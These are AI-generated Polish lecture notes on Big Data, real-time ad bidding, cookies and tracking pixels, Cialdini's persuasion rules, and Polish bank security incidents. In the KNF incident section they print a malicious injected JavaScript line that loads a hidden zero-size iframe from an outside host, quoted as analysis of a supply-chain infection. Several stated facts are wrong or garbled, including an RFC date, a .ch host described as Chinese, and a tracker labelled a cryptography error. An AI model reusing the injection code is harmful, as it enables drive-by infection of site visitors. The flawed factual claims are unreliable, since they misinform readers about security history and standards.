# Kimi K2 Thinking - Run 3

Token count: 13832
Word count: 4978
Character count: 38181

---

# BARDZO SZCZEGÓŁOWA NOTATKA Z WYKŁADU: BIG DATA, BEZPIECZEŃSTWO I SOCJOTECHNIKA W CYFROWEJ ERZE

## WPROWADZENIE: PODSTAWOWE POJĘCIA I KONTEKST

Wykład rozpoczyna się od fundamentalnego wyjaśnienia, czym są **duże ilości danych** (Big Data) oraz jakie możliwości stwarzają one współczesnym organizacjom, zarówno komercyjnym, jak i państwowym. Pojęcie Big Data odnosi się do zbiorów informacji, które ze względu na swoją objętość, złożoność i szybkość przetwarzania wymagają nowoczesnych, zaawansowanych technologii analitycznych i przetwarzania. W przeciwieństwie do tradycyjnych baz danych, Big Data obejmuje nie tylko strukturyzowane informacje (takie jak tabele w bazach SQL), ale przede wszystkim **niestrukturyzowane dane** – teksty z mediów społecznościowych, obrazy, filmy, dzienniki logów, dane GPS, transkrypcje rozmów, a nawet sygnały z czujników IoT (Internet of Things).

**Kluczowa idea**: dane same w sobie nie mają wartości. Wartość pojawia się dopiero w momencie ich **przetwarzania i analizy**, które pozwalają wydobyć wzorce, trendy i predykcje. Współcześnie dane stały się surowcem strategicznym, często porównywanym do ropy naftowej w analogii do XX wieku. Różnica polega na tym, że dane mogą być wielokrotnie wykorzystywane, łączone w różnych konfiguracjach i nie zużywają się w procesie przetwarzania.

## SEKCJA 1: WYKORZYSTANIE BIG DATA W PRAKTYCE

### 1.1. Optymalizacja serwisów i responsywność

Pierwszy praktyczny przykład dotyczy **optymalizacji serwisów internetowych** pod kątem szybkości i responsywności. Systemy Big Data pozwalają monitorować, w jaki sposób użytkownicy poruszają się po stronie, które elementy przyciągają najwięcej uwagi, gdzie pojawiają się opóźnienia i jak długo trwa pobieranie określonych treści. Dzięki analizie zachowań tysięcy czy milionów użytkowników można:
- **Redukować czas ładowania stron** poprzez optymalizację kodu i struktury
- **Personalizować interfejsy** pod indywidualne preferencje
- **Przewidywać momenty szczytu obciążenia** i automatycznie skalować zasoby
- **Testować różne warianty (A/B testing)** w czasie rzeczywistym na dużych próbach użytkowników

### 1.2. Feedback z mediów społecznościowych i wyszukiwarek

Systemy Big Data umożliwiają **monitoring mediów społecznościowych** (social listening) – analizę postów, komentarzy, hashtagów i reakcji użytkowników na temat konkretnych produktów, usług czy marek. To pozwala firmom:
- **Oczekiwać na reakcje rynku** jeszcze przed wprowadzeniem produktu (pre-launch analysis)
- **Dostosowywać kampanie reklamowe** w czasie rzeczywistym
- **Identyfikować kryzysy reputacyjne** w zarodku
- **Segmentować rynki geograficzne** i dostosowywać ceny do lokalnych warunków

Przykład praktyczny: firma może wypuścić **reklamę produktu, który jeszcze nie istnieje** fizycznie, a na podstawie intensywności dyskusji, sentymentu i zasięgu może określić:
- Potencjalny popyt i skalę produkcji
- Optymalną cenę w różnych regionach geograficznych
- Najbardziej opłacalne kanały dystrybucji

### 1.3. Wyszukiwanie obrazów i geolokalizacja

Wykład wspomina o możliwościach wyszukiwarek takich jak **Yandex czy Google Images**, które umożliwiają **wyszukiwanie według obrazu**. Technologia ta, oparta na **sztucznej inteligencji i uczeniu maszynowym**, pozwala na:
- Zidentyfikowanie obiektów na zdjęciu
- Znalezienie podobnych obrazów w indeksowanej bazie
- Grupowanie obrazów według cech wizualnych (twarze, lokalizacje, przedmioty)
- Odnajdywanie źródeł grafik i weryfikację autentyczności

Ma to zastosowanie zarówno w **wywiadzie gospodarczym** (monitoring konkurencji), jak i w **bezpieczeństwie** (wykrywanie deepfake'ów, weryfikacja tożsamości).

**[WSTAW SLIDE 159-160]**

Na slajdach 159-160 prezentowane są **grafy sieci społecznościowych Twitter (obecnie X)**, które pokazują strukturę interakcji użytkowników:
- **Support Network (Sieć wsparcia)** – centralny hub (np. konto DellCares) połączony z wieloma użytkownikami, którzy nie łączą się ze sobą nawzajem, ale komunikują tylko z hubem
- **Broadcast Network (Sieć rozgłoszeniowa)** – centralny hub rozsyła informacje do wielu odbiorców, którzy mogą je przekazywać dalej, ale nie tworzą gęstej sieci wzajemnych powiązań

Te wizualizacje ilustrują, jak dane o interakcjach umożliwiają **identyfikacją influencerów, grup docelowych i wzorców komunikacji**. Analiza takich grafów pozwala przewidzieć, jak informacje rozprzestrzeniają się w sieci i kto ma największy wpływ na opinię publiczną.

---

## SEKCJA 2: SYSTEMY KONTROLI PAŃSTWOWEJ I PODATKOWEJ

### 2.1. Jednolity Plik Kontrolny (JPK)

Wykład przechodzi do bardzo konkretnego przykładu z polskiej rzeczywistości: **Jednolitego Pliku Kontrolnego (JPK)**. To system wymuszony przez polskie Ministerstwo Finansów, którego celem jest **automatyzacja i uszczelnienie systemu podatkowego**.

**Historia i ewolucja:**
Pierwotnie, do 2018 roku, firmy wysyłały JPK raz w miesiącu. Plik ten zawierał:
- **JPK_KR** – dane z ksiąg rachunkowych
- **JPK_WB** – wyciągi bankowe
- **JPK_MAG** – stany magazynowe
- **JPK_VAT** – ewidencja VAT (zakupy i sprzedaż)
- **JPK_FA** – faktury VAT
- **JPK_PKPIR** – przychody i rozchody (KPiR)
- **JPK_EWP** – ewidencja przychodów
- **JPK_SF** – sprawozdania finansowe

**Problem:** Wysyłanie raz w miesiącu oznaczało **brak możliwości weryfikacji w czasie rzeczywistym**. Ministerstwo nie mogło śledzić transakcji na bieżąco, co umożliwiało manipulacje i ukrywanie obrotów.

**Rozwiązanie:** Od 1 stycznia 2020 roku wprowadzono **JPK_VDEK** (Vat Deklaracja), który zastąpił plik JPK_VAT oraz deklarację VAT, a od 2024 roku uruchomiono **Krajowy System e-Faktur (KSeF)**, gdzie faktury są wysyłane do Ministerstwa Finansów **w czasie rzeczywistym**, w momencie ich wystawienia.

**[WSTAW SLIDE 162]**

Slajd 162 pokazuje strukturę JPK i podmioty zobowiązane do jego stosowania:
- Mikroprzedsiębiory (do 10 pracowników i 2 mln euro obrotu)
- Małe przedsiębiorstwa (do 50 pracowników i 10 mln euro)
- Średnie przedsiębiorstwa (do 250 pracowników i 50 mln euro)
- Duże przedsiębiorstwa (powyżej tych progów)

### 2.2. Prognoza: "Jutro może zaskoczyć"

Wykład zawiera **prognozę** z 2018-2019 roku, która w 2024 roku zaczyna się spełniać: **indywidualna cena produktów w zależności od klienta**.

**Przykład:** Klient A i B kupują tę samą czekoladę. Klient A dostaje ją za **6 zł**, a klient B za **10 zł**. Różnica 4 zł jest interpretowana jako **dodatkowy przychód** dla klienta A, co może być traktowane jako **sprzedaż danych osobowych** (zgodnie z interpretacją podatkową).

Dlaczego? Ponieważ klient A, który zaakceptował warunki świadczenia usług i wyraził zgodę na przetwarzanie danych, **de facto wykonuje pracę** – sprzedaje swoje dane w zamian za rabat. W rozliczeniu rocznym (PIT) może to być traktowane jako **dochód**. Ten przykład pokazuje, jak **regulacje podatkowe ewoluują wraz z technologią** i jak państwo może zacząć traktować dane jako dobro majątkowe.

**[WSTAW SLIDE 163]**

Slajd 163 ilustruje tę sytuację: Klient A płaci 6 zł, Klient B płaci 10 zł, a różnica 4 zł to "pozyskane (sprzedane) dane", które mogą być rozliczane w zeznaniu rocznym PIT jako dodatkowy przychód.

### 2.3. E-paragon

Kolejnym etapem jest **e-paragon**. Początkowo e-paragon funkcjonował tylko w **kasach wirtualnych**, ale od 2020 roku możliwe jest wystawianie i wydawanie e-paragonu w postaci elektronicznej **bez konieczności drukowania** także na kasach stacjonarnych.

**Korzyści dla sprzedawcy:**
- Oszczędność papieru i toneru
- Szybsza obsługa klienta
- Automatyzacja procesów księgowych

**Korzyści dla klienta:**
- Wybór formy paragonu (papierowy lub elektroniczny)
- Brak ryzyka zniszczenia paragonu
- Łatwe przechowywanie i wyszukiwanie

**[WSTAW SLIDE 164]**

Slajd 164 pokazuje komunikat Ministerstwa Finansów, że wprowadzenie e-paragonu to wygoda dla sprzedawcy i klienta, ale także oznacza, że **Ministerstwo Finansów nie będzie śledzić procesu przesyłania e-paragonu klientowi**. To wcale nie oznacza braku monitoringu – systemy dwukierunkowe mogą automatycznie przesyłać dane do centralnych baz.

**Uwaga autora wykładu:** Dane z paragonów są **bezcenne** dla banków, marketów i firm organizujących sprzedaż. Hurtowo mogą być sprzedawane **amerykańskim Big Techom**. To ogromne pieniądze – preferencje klientów w bardzo dokładnej, ziarnistej formie są towarem.

---

## SEKCJA 3: REAL TIME BIDDING (RTB) – AUKCJA DANYCH UŻYTKOWNIKA

### 3.1. Ekosystem reklamy cyfrowej

Wykład przechodzi do mechanizmu **Real Time Bidding (RTB)** – aukcji w czasie rzeczywistym, która odbywa się za każdym razem, gdy użytkownik wchodzi na stronę z powierzchniami reklamowymi. Cały proces trwa około **200 milisekund** i jest niewidoczny dla użytkownika.

**Uczestnicy ekosystemu:**

1. **Reklamodawca (Advertiser)** – firma, która chce wyświetlić swoją reklamę
2. **Agencja mediowa** – pośrednik planujący kampanie
3. **DSP (Demand Side Platform – Platforma Popytu)** – system, który kupuje powierzchnię reklamową w imieniu reklamodawcy
4. **Broker danych (Data Broker)** – firma gromadząca i profilująca dane użytkowników
5. **DMP (Data Management Platform – Platforma Zarządzania Danymi)** – system przechowujący i analizujący profile użytkowników
6. **Ad Exchange (Giełda reklam)** – cyfrowa giełda, gdzie odbywa się aukcja
7. **SSP (Supply Side Platform – Platforma Podaży)** – system strony wydawcy, który sprzedaje powierzchnię reklamową

**[WSTAW SLIDE 166]**

Slajd 166 pokazuje **Look-alike modeling** – proces, w którym broker danych analizuje **bazę obecnych klientów (Customer Audience Match - CAM)** reklamodawcy, a następnie wyszukuje w swoich zasobach **użytkowników o podobnym profilu** (look-alike). To pozwala reklamodawcy dotrzeć do nowych, potencjalnych klientów, którzy mają podobne cechy demograficzne, zainteresowania i zachowania do już istniejących klientów.

### 3.2. Jak działa aukcja RTB

Proces aukcji wygląda następująco:

1. Użytkownik wchodzi na stronę
2. Strona wysyła żądanie do **SSP**
3. SSP wysyła **zapytanie na giełdę reklam (Ad Exchange)**
4. Zapytanie zawiera: **identyfikator użytkownika, płeć, rok urodzenia, numer IP, lokalizację, zainteresowania, link do strony, z której użytkownik przyszedł, treść wyszukiwania**
5. **Giełda** wysyła zapytanie do wielu **DSP**
6. DSP analizuje, czy użytkownik pasuje do profilu klienta reklamodawcy
7. DSP wysyła **ofertę cenową** (np. 0,005 USD za wyświetlenie)
8. Giełda wybiera **najwyższą ofertę**
9. Wygrana reklama jest wyświetlana użytkownikowi

**[WSTAW SLIDE 167]**

Slajd 167 ilustruje **zapytanie wysyłane na giełdę reklam**, które zawiera szczegółowe dane użytkownika. Jest to **aukcja naszego profilu** – w czasie 200 milisekund różne firmy decydują, czy chcą kupić możliwość wyświetlenia nam reklamy i za ile.

**[WSTAW SLIDE 168]**

Slajd 168 pokazuje pełny obraz **ekosystemu RTB** z Ad Exchange pośrodku, DSP po stronie reklamodawcy, SSP po stronie wydawcy i DMP jako centralne repozytorium danych.

**[WSTAW SLIDE 169]**

Slajd 169 przedstawia **Platformę Popytu (DSP)** oraz **Platformę Zarządzania Danymi (DMP)** i ich wzajemne powiązania z brokerem danych oraz reklamodawcą.

### 3.3. Synchronizacja ciasteczek (Cookie Syncing)

Po zakończonej aukcji następuje **synchronizacja identyfikatorów użytkownika** pomiędzy różnymi platformami. Dzięki temu **DSP (działająca dla reklamodawcy)** rozpoznaje użytkownika w kolejnych aukcjach i może budować jego dokładniejszy profil.

**[WSTAW SLIDE 170]**

Slajd 170 ilustruje mechanizm **Cookie Syncing/Matching**: użytkownik odwiedza stronę, przekierowanie do DSP, które ustawia swoje ciasteczko i synchronizuje ID z DMP. Dzięki temu w kolejnych aukcjach platformy mają spójny identyfikator użytkownika.

---

## SEKCJA 4: TECHNICZNE ASPEKTY ŚLEDZENIA – CIASTECZKA

### 4.1. HTTP Cookies – RFC 2965

Następnie wykład wchodzi w **techniczne szczegóły ciasteczek HTTP** (cookies), odwołując się do dokumentu **RFC 2965** (Request for Comments – standard IETF). Cookies to małe pliki tekstowe, które serwer HTTP wysyła do przeglądarki użytkownika i które przeglądarka przechowuje, a następnie odsyła przy kolejnych żądaniach do tego samego serwera.

**RFC 2965** definiuje:
- **Set-Cookie header** – nagłówek ustawiający ciasteczko
- **Cookie header** – nagłówek odsyłający ciasteczko do serwera
- **Atrybuty**: Expires (wygaśnięcie), Max-Age (maksymalny czas życia), Domain (domena), Path (ścieżka), Secure (tylko HTTPS), HttpOnly (niedostępne dla JavaScript)

**[WSTAW SLIDE 171]**

Slajd 171 pokazuje fragment **RFC 2965** z 2011 roku, który definiuje HTTP State Management Mechanism (mechanizm zarządzania stanem). To dokument, który formalizuje, jak ciasteczka mają działać w protokole HTTP.

**Dlaczego to ważne?** Cookies to podstawowy mechanizm, który umożliwia **sesje użytkowników, personalizację i śledzenie zachowań**. Bez cookies nie byłoby możliwe utrzymanie stanu zalogowania, koszyka zakupowego czy preferencji użytkownika.

### 4.2. DNS Cookies – RFC 7873

Wykład wspomina również o **ciasteczkach DNS**, co jest bardziej egzotycznym zagadnieniem. **DNS (Domain Name System)** to protokół tłumaczący nazwy domen (np. google.com) na adresy IP. **RFC 7873** z 2016 roku wprowadza **DNS Cookies** jako mechanizm zabezpieczający przed atakami typu amplification i cache poisoning, ale także umożliwiający śledzenie.

**[WSTAW SLIDE 172-173]**

Slajdy 172-173 pokazują fragment dokumentu **RFC 7873** opisującego DNS Cookies i ich zastosowanie w zabezpieczaniu transakcji DNS. Choć głównym celem jest bezpieczeństwo, to ciasteczka DNS mogą być wykorzystane do **identyfikacji użytkowników** w sposób niezależny od przeglądarki.

**Praktyczne znaczenie:** Nawet jeśli użytkownik blokuje cookies w przeglądarce i używa VPN, to **żądanie DNS** (które jest niezbędne do załadowania strony) może nosić unikalny identyfikator, który pozwala na profilowanie.

---

## SEKCJA 5: ULTRA-NIEWIDOCZNE TRACKERY – 1-PIKSELOWY GIF

### 5.1. Konwersja użytkownika w towar

Wykład przedstawia jeden z najbardziej subtelnych mechanizmów śledzenia: **1-pikselowy obrazek GIF** osadzany w stronie. Jest to niewidoczny dla oka użytkownika element o rozdzielczości 1x1 piksela, który jednak wykonuje pełną telemetrię.

**[WSTAW SLIDE 178]**

Slajd 178 pokazuje **wiresharkowy zrzut pakietów** oraz detekcję pliku GIF z serwisu Niebezpiecznik.pl. Plik ma standard **GIF89a**, rozmiar **1x1 piksel**, objętość **44 bajty**. Te 44 bajty to **352 bity** informacji, które mogą przenosić unikalny identyfikator.

**Jak to działa?**
1. Przeglądarka ładuje stronę
2. W treści strony jest ukryty element: `<img src="https://tracker.example.com/pixel.gif?id=12345" width="1" height="1">`
3. Żądanie pobrania tego obrazka jest wysyłane do serwera trackera
4. Serwer otrzymuje:
   - **Adres IP użytkownika**
   - **User-Agent** (informacje o przeglądarce i systemie operacyjnym)
   - **Referer** (adres strony, na której był obrazek)
   - **Ciasteczka** (jeśli użytkownik je ma)
   - **Dokładny timestamp** żądania

**[WSTAW SLIDE 179]**

Slajd 179 pokazuje listę **16 weryfikowalnych firm**, które trackują użytkowników na stronach rządowych i służby zdrowia. Są to firmy takie jak: Google, Facebook, Twitter, Adobe, Amazon, Oracle i wiele specjalistycznych firm ad-techowych. Nawet strony publiczne, finansowane z podatków, zawierają trackery komercyjne.

### 5.2. Wysoka rozdzielczość śledzenia

Jeśli jeden piksel może przenosić identyfikator, to **dwa piksele** mogą przenosić znacznie więcej informacji – np. identyfikator sesji plus pozycję na stronie. Pozwala to na:
- **Heatmapy** – mapy ciepła pokazujące, gdzie użytkownik klika
- **Scroll tracking** – śledzenie, jak dalej użytkownik przewija stronę
- **Czas spędzony na każdej sekcji strony**
- **Sekwencję odwiedzanych elementów**

To pozwala budować **niezwykle szczegółowe profile behawioralne**, które są znacznie cenniejsze niż statyczne dane demograficzne.

---

## SEKCJA 6: DANE W SEKTORZE PUBLICZNYM I MEDYCZNYM

### 6.1. Raport o trackerach na serwisach publicznych

Wykład wspomina o raporcie z 2019 roku (prawdopodobnie z organizacji Civil Liberties Union for Europe), który przeanalizował **serwisy rządowe i medyczne w Europie** pod kątem trackerów. Badanie objęło strony z następujących krajów: **Irlandia, Niemcy, Wielka Brytania, Hiszpania, Francja**.

**[WSTAW SLIDE 181]**

Slajd 181 przedstawia **screenshot z raportu** pokazujący, że nawet wrażliwe serwisy, takie jak te informujące o:
- **HIV/AIDS**
- **Ciąży (Pregnancy)**
- **Chorobach psychicznych (Mental Illness)**
- **Uzależnieniu od alkoholu (Alcoholism)**
- **Raku (Cancer)**

Zawierają trackery komercyjne. Użytkownicy szukający pomocy w sprawach wrażliwych są **profilowani** przez firmy reklamowe.

**Zagrożenia:**
- **Ujawnienie wrażliwych informacji zdrowotnych** pracodawcom czy ubezpieczycielom (przez profilowanie)
- **Dyskryminacja cenowa** (np. wyższe ceny ubezpieczenia zdrowotnego)
- **Naruszenie prywatności** w najbardziej wrażliwych obszarach życia

**Polska w raporcie:** Autorzy raportu znaleźli tylko **2 polskie serwisy**, co oczywiście nie odzwierciedla rzeczywistości – jest ich znacznie więcej, ale nie było polskiego partnera badawczego, który by je zidentyfikował.

---

## SEKCJA 7: SOCJOTECHNIKA I INŻYNIERIA SPOŁECZNA

### 7.1. Definicja i historia

**Socjotechnika (Social Engineering)** to **manipulacja psychologiczna** mająca na celu skłonienie ludzi do wykonania określonych działań lub ujawnienia poufnych informacji. To nie jest nowe zjawisko – historia socjotechniki sięga lat 50. i 60. XX wieku, kiedy pojawiały się **pisma wyskakujące w skrzynkach pocztowych** (tzw. "chain letters"), potem **maile phishingowe**, a teraz **ataki telefoniczne i wideo**.

**[WSTAW SLIDE 185-186]**

Slajdy 185-186 pokazują **przykładowe pisma** – "Przedsiębiorcze wezwanie do zapłaty" w sprawie rzekomego naruszenia praw autorskich przez użycie BitTorrent. Jest to klasyczny przykład **automatyzowanego scamu**, gdzie firma **Lex Superior** wysyła masowo wezwania na podstawie monitorowania sieci BitTorrent.

**Elementy socjotechniki w tym przypadku:**
- **Nazwa firmy brzmi jak kancelaria prawnicza** (budzi autorytet)
- **Odwołanie do konkretnego przepisu prawnego** (art. 116 ust. 1 i 4 Ustawy o prawie autorskim)
- **Groźba kary** (do 2 lat więzienia)
- **Krótki termin** (7 dni) – presja czasowa
- **Konkretne techniczne szczegóły** (hash aplikacji) – budujące wiarygodność

### 7.2. 6 fundamentalnych reguł socjotechniki

Wykład przedstawia **6 reguł perswazji** opisanych przez psychologa Roberta Cialdiniego, które socjotechnicy wykorzystują:

**[WSTAW SLIDE 194]**

Slajd 194 pokazuje schemat komunikacji: werbalnej (opartej na słowach) i niewerbalnej (gesty, mimika, kontakt wzrokowy).

#### 1. Reguła wzajemności
**"W odpowiedzi na dobro (pomoc, wsparcie, podarunek) czujemy natychmiastową, nieodpartą chęć odwdzięczenia się."**

Przykład w praktyce:
- **Darmowe próbki w supermarketach** – poczęstunek obliguje do zakupu
- **Darmowe kursy/webinary** – uczestnik czuje się zobowiązany do kupienia pełnego produktu
- **Darmowe gry mobilne** – poziomów nie da się przejść bez mikropłatności

Jak się bronić? **Świadomość mechanizmu**. Gdy czujesz presję odwdzięczenia się, zastanów się, czy to naturalna potrzeba, czy manipulacja.

#### 2. Reguła konsekwencji
**"Angażując się w coś, będziemy dążyć do realizacji zamierzonego celu (impuls aktywujący)."**

Mechanizm:
- Małe zobowiązanie (np. podpisanie petycji online) prowadzi do większego (np. wpłaty pieniędzy)
- **Foot-in-the-door technique** ("stopa w drzwiach") – zacznij od małej prośby, potem idź na większą
- **Sunk cost fallacy** – im więcej zainwestowaliśmy czasu/energii/pieniędzy, tym trudniej się wycofać

Jak się bronić? **Ustaw sobie z góry granice** i ich nie przekraczaj, niezależnie od tego, ile już zainwestowałeś.

#### 3. Reguła dowodu społecznego
**"Łatwiej nas przekonać do czegoś, jeśli udowodnimy, że inni też tak myślą lub się zachowują."**

Mechanizm biologiczny:
- **Ewolucyjnie** – na sawannie ci, którzy nie uciekali z grupą przed drapieżnikiem, ginęli
- **Ludzie są stadnymi zwierzętami** – podświadomie naśladujemy innych
- **Popularność = wiarygodność** – produkty z wysokimi ocenami sprzedają się lepiej

Przykłady:
- **Sondaże opinii publicznej** – pokazują, co "inni" myślą
- **Opinie i recenzje** – nawet jeśli są fałszywe, wpływają na decyzje
- **Licznik wyświetleń/kliknięć** – "już 10 000 osób kupiło ten produkt"

Jak się bronić? **Zadawaj pytania**: "Czy ja naprawdę tego potrzebuję, czy tylko dlatego, że inni to mają?"

#### 4. Reguła sympatii
**"Jeśli kogoś lubimy, chętniej ulegamy jego prośbom."**

Co buduje sympatię:
- **Podobieństwo** – "jesteśmy z tego samego miasta"
- **Komplementy** – chwalenie, nawet oczywiste
- **Atrakcyjność fizyczna** – ludzie bardziej ufają atrakcyjnym osobom
- **Znane twarze** – aktorzy w reklamach

Przykład:
- **Reklamy z aktorami** – "Marta Manowska poleca..."
- **Chatboty z przyjaznym avatarem** – wzbudzają sympatię

Jak się bronić? **Rozróżniaj sympatię od wiarygodności**. Sympatia nie oznacza, że ktoś ma rację.

#### 5. Reguła autorytetu
**"Trudno sprzeciwić się komuś, kto wydaje się lub jest postawiony wyżej niż my, wydaje się mądrzejszy, bardziej doświadczony."**

Mechanizm:
- **Uniformy** – lekarz, policjant, żołnierz
- **Tytuły** – doktor, profesor, ekspert
- **Wizerunek medialny** – "gadające głowy" w TV
- **Specjalistyczne słownictwo** – buduje wrażenie kompetencji

Jak się bronić? **Zadawaj pytania**. Ekspert, który nie potrafi wyjaśnić czegoś prostym językiem, często sam nie rozumie tematu. **Konsensus informacyjny** (uzgodnienie wspólnego poziomu zrozumienia) przełamuje autorytet.

#### 6. Reguła niedostępności i wartości
**"Wzrasta przekonanie o wartości czegoś, co jest czasowo lub długotrwale niedostępne."**

Mechanizm:
- **Ograniczona czasowo oferta** – "tylko do jutra"
- **Limitowana edycja** – "tylko 100 sztuk"
- **Ekskluzywność** – "dla członków klubu"
- **Scarcity (rzadkość)** – im mniej, tym bardziej pożądane

Kombinacja z regułą wartości: **towar niedostępny = wartościowy**, nawet jeśli koszt produkcji był niski.

Jak się bronić? **Zwolnij tempo**. Pytaj: "czy naprawdę potrzebuję tego TERAZ, czy tylko dlatego, że jest limitowane?"

### 7.3. Socjotechnika w erze cyfrowej

Wykład podkreśla, że **kanały się zmieniają, ale mechanizmy pozostają te same**:
- **Poczta papierowa** → **E-mail** → **Telefon** → **Wideo (deepfake)**
- **Chain letters** → **Phishing** → **Vishing (voice phishing)** → **Deepfake video calls**

**[WSTAW SLIDE 194]**

Slajd 194 pokazuje **schemat ataków cyberprzestrzennych**, od wirusów (robaków) i trojanów, przez włamania, naruszenia praw autorskich, SPAM, aż po ataki DDoS i terroryzm cybernetyczny.

**Atak na użytkownika, nie na system**: w przyszłości ataki mogą skupiać się nie na łamaniu zabezpieczeń technicznych, ale na **manipulacji chemiczną mózgu pracownika** – wykorzystaniu algorytmów do wykrywania stanów emocjonalnych i dopasowania treści tak, aby wywołać określone reakcje.

---

## SEKCJA 8: PRAKTYCZNE PRZYKŁADY ATAKÓW I PŁATNOŚCI

### 8.1. Atak na klientów banku BZ WBK (obecnie Santander) – 2016

W maju 2016 roku klienci BZ WBK otrzymywali **fałszywe maile** podszywające się pod bank. Mailsy zawierały link do **fałszywej strony logowania**, która była niemal identyczna z oryginałem.

**[WSTAW SLIDE 200-201]**

Slajdy 200-201 pokazują fałszywą stronę BZ WBK z komunikatem: "Dostęp do Twojego konta BZ WBK został zablokowany. W celu odzyskania dostępu prosimy o weryfikację właściciela rachunku, logując się na www.bawbk.pl/weryfikacja". Link prowadził do phishingowej strony.

**Co było ciekawe:**
- BZ WBK **miał już dwuskładnikową autoryzację**, więc samo hasło nie wystarczyło
- Atak mógł mieć inny cel – **wyłączenie autoryzacji SMS-em dla płatności Przelew24**

W marcu 2016 klienci zauważyli, że ich ustawienia **Przelew24** zmieniły się z "wymagaj potwierdzenia SMS-em" na "nie wymagaj". BZ WBK odpowiedział, że zmiana była we wrześniu 2015 i dotyczyła transakcji do 10 000 zł.

**Analiza techniczna:**
- **Błąd programistyczny**: przy zmianie oprogramowania ktoś nieodpowiednio policzył pola w rekordzie ustawień
- Zamiast domyślnie ustawić **max security (wymagaj potwierdzenia)**, ustawiono **min security (nie wymagaj)**
- To był **błąd ludzki**, nie cyberataku – ale efekt był taki, jakby to był atak: **podatność na kradzież pieniędzy**

**[WSTAW SLIDE 203]**

Slajd 203 pokazuje oświadczenie BZ WBK, że zmiana sposobu autoryzacji została wprowadzona we wrześniu 2015 i nie wymaga potwierdzenia SMS-em dla transakcji do 10 000 zł, co jest **standardowym, domyślnym limitem**.

### 8.2. Tracker na stronie mBanku – 2015/2016

Wykład wspomina incydent z **mBankiem**, gdzie w części zalogowanej (po stronie klienta) znajdował się **tracker Gemius (get.2u.pl)**.

**[WSTAW SLIDE 205]**

Slajd 205 pokazuje request do `ghmpl.hit.gemius.pl` wysyłany z zalogowanej sesji mBanku. Zawiera:
- `GET /redot.gif` – request do trackera Gemius
- `Cookie: Gdyn=1` – ciasteczko identyfikujące użytkownika
- `Referer: https://online.mbank.pl/pl` – pokazuje, że request wysłany z banku

**Dlaczego to niedopuszczalne?**
- **Żaden zewnętrzny skrypt/trackerek nie powinien być obecny w sekcji zalogowanej banku**
- Tracker mógłby **przekazać informacje o saldzie konta** (widocznym na stronie) brokerowi danych
- Broker mógłby **sprzedać te informacje** do innych podmiotów, tworząc **super-szczegółowy profil finansowy użytkownika**

**Tłumaczenie mBanku:**
- Dane wysyłane były **anonimowo**
- Gemius nie przekazywał danych innym podmiotom
- Dane służyły **mierzeniu ruchu na stronie banku**

**Ale:** To **błąd kryptografii z fazy post-produkcyjnej**. Nie powinno być możliwości, żeby tracker w ogóle załadował się w sekcji zalogowanej. Nawet jeśli dane są "anonimowe", to **adres IP + timestamp + zachowanie na stronie** pozwalają na łatwą identyfikację.

### 8.3. Wywiad gospodarczy przez dane

Wykład podaje przykład, jak **piksele i trackery** mogą służyć **wywiadowi gospodarczemu**.

**Scenariusz:**
1. Pracownik firmy X ma problem techniczny
2. Szuka rozwiązania w Google, Stack Overflow, forach
3. Wchodzi na strony z **trackersami**
4. Broker danych gromadzi informacje o tym, czego szuka pracownik
5. Po zakupieniu hurtowej bazy danych, konkurencja może **zrekonstruować projekt**, nad którym pracuje firma X

**[WSTAW SLIDE 178]**

Slajd 178 (ponownie) – ten sam piksel z Niebezpiecznika służy jako dowód, że **nawet specjalistyczne serwisy security mają trackery**. Jeśli pracownik bezpieczeństwa wchodzi na takie strony, jego zachowanie jest śledzone.

### 8.4. Atak na KNF (Komisję Nadzoru Finansowego)

Wykład wspomina incydent z **KNF sprzed 10 lat**, gdzie strona KNF nie miała szyfrowania (HTTPS) i pliki do pobrania były infekowane.

**[WSTAW SLIDE 207-208]**

Slajdy 207-208 pokazują **zainfekowany kod JavaScript** na stronie KNF:
```javascript
document.write('<div id="efi-pTk" style="left:-2144px;position:absolute;top:0px;"><iframe src="https://sap.misapor.ch/vishop/view.jsp?pagenum=1" width="0px" height="0px"></iframe></div>');
```

- **Src="https://sap.misapor.ch"** – przekierowanie przez serwer w Chinach
- **Width/height 0px** – niewidoczny iframe
- **Hashes plików MD5, SHA1, SHA256** – pokazujące infekcję

**Efekt:**
- Pracownicy banków ściągający dokumenty z KNF otrzymywali **infekcje**
- To był **atak supply chain** – atak nie na bank bezpośrednio, ale na **źródło wiarygodnych dokumentów**

**[WSTAW SLIDE 209]**

Slajd 209 pokazuje **schemat systemu obiegu informacji** z punktami wrażliwymi: emisja ujawniająca, podstuchy, niewłaściwe połączenia, kradzież danych, nieuprawniony dostęp.

---

## SEKCJA 9: CZYNNIK LUDZKI W BEZPIECZEŃSTWIE

### 9.1. Typy pracowników i ich podatności

Wykład wprowadza **klasyfikację typów użytkowników** i ich charakterystyk w kontekście bezpieczeństwa:

**[WSTAW SLIDE 197]**

Slajd 197 (chociaż nie ma go w transkrypcji, ale jest wspomniany) pokazuje charakterystyki potencjalnych pracowników:
- **Aktualizator** – kolekcjonuje stare wersje programów
- **Amator włamań** – bawi się w "hacking" małych firm
- **Kompresor** – kopiuje wszystko, co ma pod ręką
- **No-life** – ma ogromną kolekcję pirackiego oprogramowania
- **Operator szalonej matrycy** – wielokrotne nagrywanie i powielanie plików
- **Pedant** – precyzyjnie kataloguje pirackie materiały
- **Wesołek** – kolekcjoner filmów komediowych i memów

Każdy typ ma inne **podatności**, które mogą być wykorzystane w ataku socjotechnicznym.

### 9.2. Czynnik ludzki jako najsłabsze ogniwo

**Prawdy o czynniku ludzkim:**
- **Nie jesteśmy odporni na socjotechnikę** – nawet eksperci od bezpieczeństwa mogą się dać złapać
- **Niektórzy wykorzystują socjotechnikę podświadomie** – nie tylko atakujący, ale też sprzedawcy, politycy
- **Możemy podnieść poprzeczkę percepcji** – być bardziej czujni

**[WSTAW SLIDE 197]**

Slajd 197 (ponownie) można interpretować jako **analizę ryzyka ludzkiego**. Każdy typ pracownika reprezentuje inne **zagrożenie wewnętrzne** (insider threat).

### 9.3. Przykład: Idea Bank – wyciek maili

W styczniu 2015 roku **Idea Bank** (obecnie już nieistniejący) wysłał do klientów maila, w którym w polu **"Do"** (To) były **wszystkie adresy email wszystkich klientów**. To był klasyczny **wyciek danych**.

**Możliwe przyczyny:**
1. **Nowy pracownik, nieprzeszkolony** – nie wiedział, jak wysłać masową korespondencję
2. **Pracownik przeszkolony, ale nieuważny** – popełnił błąd przez zbytnią rutynę
3. **Pracownik długoletni, ale z innego działu** – nie wiedział, że inaczej się robi mailing do klientów

**Kogo to wina?**
- **Czynnik ludzki** – podstawowa przyczyna
- **System** – nie powinien pozwolić na wysłanie maila z tylu adresami w polu "Do"
